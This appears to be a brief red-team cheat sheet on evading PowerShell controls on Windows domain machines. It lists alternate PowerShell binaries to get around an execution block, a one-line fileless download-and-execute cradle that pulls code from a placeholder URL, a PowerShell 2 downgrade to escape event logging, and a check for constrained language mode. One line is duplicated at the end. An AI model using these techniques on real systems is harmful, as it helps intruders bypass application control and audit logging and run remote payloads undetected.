

> [!NOTE] Pro Tips!
> Use PowerShell 2 or older as event logging was introduced in PowerShell 3! Look at PowerShell history to see commands that are used and may not get flagged! 

All domain users are disallowed from running:
`%SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe`

Try running:
- `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe`
- `PowerShell_ISE.exe`


Fileless execution:
```
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('URL to download the file from'); <follow-on commands>"
```


Event logging bypass. Use PowerShell 2. Open with Run or cmd if cmd is not suspicious. Running `powershell.exe -version 2` will always be logged!:
```
/path/to/powershell 2
```

Get constrained language mode:
```powershell-session
$ExecutionContext.SessionState.LanguageMode
```

All domain users are disallowed from running:
`%SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe`

